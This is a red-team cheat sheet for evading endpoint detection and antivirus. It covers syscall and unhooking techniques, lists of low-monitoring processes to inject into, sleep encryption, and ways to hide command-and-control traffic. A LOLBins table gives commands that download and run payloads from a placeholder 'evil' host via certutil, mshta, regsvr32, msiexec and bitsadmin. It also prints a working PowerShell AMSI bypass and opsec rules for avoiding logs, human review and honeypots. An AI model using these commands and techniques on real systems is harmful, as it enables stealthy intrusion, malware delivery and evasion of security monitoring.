# EDR/AV Bypass and Stealth Operations Cheat Sheet

> Source: summaries of practical red-team experience from multiple engagements (2024-2026)
> When to use: reference when you need to operate in an environment protected by EDR/AV

---

## Detection Layers and Corresponding Bypasses

| Detection layer | What the EDR does | Bypass idea |
|--------|-----------|---------|
| Static signatures | Matches hashes/characteristics of known malicious files | custom compilation, encrypted payload, modify characteristics |
| User-mode hooks | Hooks ntdll.dll to monitor API calls | direct system calls / Unhooking / bring your own ntdll |
| Kernel callbacks | Registers process/thread/image-load callbacks | callback removal (requires a driver) / injection into legitimate processes |
| ETW | Collects events via ETW | Patch EtwEventWrite / disable the provider |
| Behavior analysis | Analyzes call sequences and behavior patterns | delayed execution / spread-out operations / mimic normal behavior |
| Memory scanning | Periodically scans process memory | heap encryption / encrypt the payload while sleeping / module stomping |
| Network detection | Analyzes outbound traffic characteristics | domain fronting / legitimate service tunneling / encryption |

---

## Practical Bypass Techniques

### 1. Direct System Calls (Bypass User-Mode Hooks)

```
Principle: call the kernel directly with the syscall instruction, without going through ntdll.dll
Tools: SysWhispers3 / HellsGate / TartarusGate
Effect: bypasses all user-mode hooks
```

### 2. Unhooking (Restore the Original ntdll)

```
Method A: re-map ntdll.dll from disk
Method B: load a clean copy from the KnownDlls directory
Method C: copy the .text section from a suspended process
Effect: restores hooked APIs to their original state
```

### 3. Process Injection (Choose a Low-Monitoring Target)

```
Recommended injection targets (low monitoring):
- RuntimeBroker.exe
- sihost.exe
- taskhostw.exe
- explorer.exe (slightly higher risk)

Avoid injecting into:
- lsass.exe (heavily monitored)
- svchost.exe (a focus for some EDRs)
- powershell.exe / cmd.exe
```

### 4. Module Stomping

```
Principle: write the payload into the .text section of an already-loaded legitimate DLL
Effect: memory scans see a legitimate module, not suspicious RWX memory
```

### 5. Sleep Encryption (Ekko/Zilean)

```
Principle: encrypt its own memory while the beacon sleeps
Effect: memory scans cannot find the payload signature
Implementation: register a Timer callback, encrypt before sleeping, decrypt after waking
```

### 6. Call Stack Spoofing

```
Principle: forge the call stack so API calls look like they come from legitimate code
Effect: bypasses behavior detection based on the call stack
```

---

## C2 Traffic Concealment

| Technique | Principle | Detection difficulty |
|------|------|---------|
| Domain fronting | The SNI and Host header of an HTTPS request differ | High |
| Cloudflare Workers | Relay through CF so it looks like normal HTTPS | High |
| Legitimate Azure/AWS services | Use cloud service APIs as the C2 channel | Extremely high |
| DNS over HTTPS | C2 data is encoded in DNS queries | Medium |
| WebSocket | Long-lived connection blended into normal Web traffic | Medium |
| ICMP tunnel | Data hidden in ICMP packets | Low (easy to spot) |

---

## LOLBins (Living Off the Land)

Using legitimate programs that ship with the system to perform malicious actions:

| Program | Purpose | Example command |
|------|------|---------|
| certutil | Download a file | `certutil -urlcache -split -f http://evil/payload.exe` |
| mshta | Execute an HTA | `mshta http://evil/payload.hta` |
| rundll32 | Load a DLL | `rundll32 evil.dll,EntryPoint` |
| regsvr32 | Load an SCT | `regsvr32 /s /n /u /i:http://evil/file.sct scrobj.dll` |
| wmic | Remote execution | `wmic /node:target process call create "cmd"` |
| msiexec | Install an MSI | `msiexec /q /i http://evil/payload.msi` |
| bitsadmin | Download a file | `bitsadmin /transfer job http://evil/payload.exe C:\payload.exe` |
| forfiles | Execute a command | `forfiles /p c:\windows /m notepad.exe /c "cmd /c calc.exe"` |

---

## AMSI Bypass (PowerShell)

```powershell
# Classic patch (may be caught by signature detection)
$a = [Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')
$b = $a.GetField('amsiInitFailed','NonPublic,Static')
$b.SetValue($null,$true)

# Stealthier: reflectively modify AmsiScanBuffer
# Or downgrade PowerShell to v2 (no AMSI)
powershell -version 2
```

---

## Operational Security (OpSec) Principles

1. **Minimal action** — touch nothing you do not have to, create nothing new when existing credentials will do
2. **Time window** — operate outside the target's working hours (reduces the chance of human review)
3. **Traffic blending** — mimic normal business traffic in C2 communication frequency and volume
4. **No tools on disk** — execute in memory, clean up when done
5. **Log awareness** — know which actions produce which logs, avoid them up front or clean up afterwards
6. **Honeypot identification** — identify honeypots before acting (unusually open services, overly tempting credentials)
7. **Segmented operations** — do not complete every step at once; spread them across multiple time windows
